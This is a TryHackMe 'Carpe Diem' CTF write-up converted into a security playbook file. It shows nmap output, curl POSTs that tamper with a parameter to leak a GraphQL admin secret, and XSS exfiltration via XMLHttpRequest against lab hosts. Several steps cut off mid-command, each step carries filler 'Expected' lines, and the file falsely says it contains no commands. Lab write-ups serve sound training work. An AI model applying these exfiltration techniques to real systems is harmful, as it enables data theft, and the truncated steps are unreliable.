---
id: challenge-m3dsec-carpe-diem-write-up-aptx1337-infosec-blog-153e86
name: m3dsec - Carpe Diem write-up | APTx1337 InfoSec Blog
description: > Source: https://aptx1337.github.io/posts/thm/carpediem1.html _**Sept 25, 2020**_
category: web
triggers: [m3dsec - carpe diem write-up aptx1337 infosec blog, web, m3dsec, carpe, diem, write-up, aptx1337, infosec, blog]
tools: [curl]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: url-writeups2-2026-12-03-d686a5a7d048
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# m3dsec - Carpe Diem write-up | APTx1337 InfoSec Blog

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `url-writeups2-2026-12-03-d686a5a7d048.json` (`TECH-9FA2BFD834057E75`)
**Source validation:** `imported`

## When to use

- m3dsec - Carpe Diem write-up | APTx1337 InfoSec Blog
- web

## Steps

### 1. Overview

Technical writeup, explaining my approach solving [Carpe Diem](https://tryhackme.com/room/carpediem1) machine from [TryHackMe](https://tryhackme.com), Created by [4ndr34zz](https://twitter.com/4nqr34z), where i’ll be explaining : 1. XSS data ex-filtration with XMLHttpRequest() 2. GraphQL Enumeration and Dumping 3. Cracking a KeePass Master Password

**Expected:** Section objective confirmed; continue to the next documented step.

### 2. Target Informations

- IP ADDRESS : 10.10.172.124 - Dificulty : Hard - Insane - Description : Recover your clients encrypted files before the ransomware timer runs out!

**Expected:** Section objective confirmed; continue to the next documented step.

### 3. Discovery & reconnaissance

A network reconnaissance against our target on the provided IP addresses to determine open ports was conducted. **Nmap Scan** m3dsec@local:~/carpe_diem.thm$ nmap -v -sC -sV -oN nmap/nmap_tcp_simple 10.10.172.124 PORT STATE SERVICE VERSION 80/tcp open http nginx 1.6.2 | http-methods: |_ Supported Methods: GET HEAD POST OPTIONS |_http-server-header: nginx/1.6.2 |_http-title: Home 111/tcp open rpcbind 2-4 (RPC #100000) | rpcinfo: | program version port/proto service | 100000 2,3,4 111/tcp rpcbind | 100000 2,3,4 111/udp rpcbind | 100000 3,4 111/tcp6 rpcbind | 100000 3,4 111/udp6 rpcbind | 100024 1 34548/udp status | 100024 1 47805/tcp6 status | 100024 1 52101/udp6 status |_ 100024 1 55962/tcp st

**Expected:** Section objective confirmed; continue to the next documented step.

### 4. Webserver Enumeration

Browsing to the IP address, we see that the client has been hacked by the Carpe Diem cyber gang, the index page was defaced, informing the client to pay or the unlock key will be deleted. Inspecting the source code, we see some javascript snippets, the most interesting one is the one with `aaa()` function: <script > function aaa(wallet) { var wallet = wallet; if (wallet.trim() === 'bc1q989cy4zp8x9xpxgwpznsxx44u0cxhyjjyp78hj') { alert('Hey! \n\nstupid is as stupid does...'); return; } var re = new RegExp("^([a-z0-9]{42,42})$"); if (re.test(wallet.trim())) { var http = new XMLHttpRequest(); var url = 'http://c4rp3d13m.net/proof/'; http.open('POST', url, true); http.setRequestHeader('Content-ty

**Expected:** Section objective confirmed; continue to the next documented step.

### 5. Flag 01 : Parameter Tampering, Cookies injection.

**Playing with Parameters, size information overflow.** From our previous code analysis, i constructed a curl command : i first tried to POST the same BTC wallet string. m3dsec@local:~/carpe_diem.thm$ curl -X POST 'http://c4rp3d13m.net/proof/' -H 'Content-type: application/json' -d '{"size":42,"proof":"bc1q989cy4zp8x9xpxgwpznsxx44u0cxhyjjyp78hj"}';echo Really?... Manipulating the size parameter to something bigger than 42, leak critical informations, like : 1. Internal ip adress 2. The fact that there is a GraphQL API 3. The Admin authentication secret pass for GraphQL API m3dsec@local:~/carpe_diem.thm$ curl -s -X POST 'http://c4rp3d13m.net/proof/' -H 'Content-type: application/json' -d '{"s

**Expected:** Section objective confirmed; continue to the next documented step.

### 6. Flag 02 : GraphQL Enumeration, KeePass database cracking

**GraphQL enumeration** Moving forward, our next step was to [enumerate the GraphQL API using XHR](https://stackoverflow.com/questions/57721150/how-to-fetch-from-graphql-server-using-xmlhttprequest). A Nice set of query payloads where given on [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) repo, i used the [Introspection query](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/GraphQL%20Injection#enumerate-database-schema-via-introspection) to dump the database schema. For XHR data Exfiltration i couldn’t find a better approach than [4ndr34zz’s](https://twitter.com/4nqr34z), by encoding the data to base64 with [atob](https://www.w3schools.com/jsref/

**Expected:** Section objective confirmed; continue to the next documented step.

### 7. Conclusion

As much as i didn’t like the fact that we had no access to the internal network of this machine, i just loved it, it forced me to learn new things, and think outside the box. and i think [4ndr34zz](https://twitter.com/4nqr34z) is planning for the second part, where we’re gonna enjoy all that internal Pivoting and Lateral Movement actions. Best Regards [m3dsec](https://twitter.com/m3dsec).

**Expected:** Section objective confirmed; continue to the next documented step.

### 8. Some Resources

* [https://labs.f-secure.com/blog/getting-real-with-xss](https://labs.f-secure.com/blog/getting-real-with-xss/) * <https://github.com/okeeffed/cheat-sheets/blob/master/js-cheat-sheet.md#local-storage> * <https://stackoverflow.com/questions/5612787/converting-an-object-to-a-string> * <https://stackoverflow.com/questions/57721150/how-to-fetch-from-graphql-server-using-xmlhttprequest> * <https://medium.com/@seanchatman/basic-graphql-with-vue-and-plain-javascript-f4ec2127e1f0> * <https://www.w3schools.com/js/js_ajax_http_response.asp> * <https://www.w3schools.com/jsref/met_win_atob.asp> [back to main()](/)

**Expected:** Section objective confirmed; continue to the next documented step.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
